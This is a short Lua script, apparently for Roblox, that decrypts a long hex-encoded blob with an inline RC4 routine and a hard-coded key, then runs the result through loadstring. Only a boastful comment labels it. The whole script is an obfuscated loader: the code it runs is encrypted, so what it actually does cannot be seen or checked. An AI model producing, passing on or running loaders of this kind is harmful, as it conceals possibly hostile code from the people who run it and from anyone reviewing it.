--[[ ⚓ El Capitan on top ]]
local k="ec2c3ad1f7fcfa6426b3fa582ef4b10166a74e6a84d52acca920e3fcf89d3729"
local d="8a1d98b55a022ed542628c9d8da5e43992d366ddb64e068c78c2d63a155ede101b9135fee0d5737542d13b8b35d0df27282df2d92e074abfbf20c4f7393f620e592fe8816e3b3a2b8b945a1fafc17b6345045527a853ad89feb85ba9a330346def82fe37bd89cad25e405356aab9484bcda4cbddca71fd83205f3c40eac3e2360f8719e73850e31d004ec24ad0d98fa9d2f4d8d1d51ae56c5a80afa0e21694a277331234fda108cf4e53e07249324cb3e6dc6e1be059819ddfe279fbf2d72e0b660dd1f4ae87f082aa93fe8bdcc762d8da4b587eefd2cd2d8fd828356813d2cadea8195fb7deb37a0386fd94f64b0a217ee44ebe1be775e7b8710b48141892f6106b10d240f8c1bb0af8094b98c913493ce25c18fd53ca020283ce1253c1864dbe190548267a2e120f8b9994fe2dd017758d477d96dc7c6a99b0f3f4c8a3e44a9240ee9a91dacb8c23feb82340ac8b493d381e96feebd12a88a22b66583f08bb5a9ee13907f8eebf9c7e2d0020c5c83276b90aa52732862e3b5979b7053d95e53af66b9e49cf4dd66836906e2e68f1238724172d69c366115690819d9c64223811149d729e34110c53d073f9b4b840e059c9cdaf2cbaee22320bcbcb50a9cd39e6e17c7a2a23fa8a949919da93a8a9638b5f1131ab677c5178d4d2f4857f2fdea57f2c"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
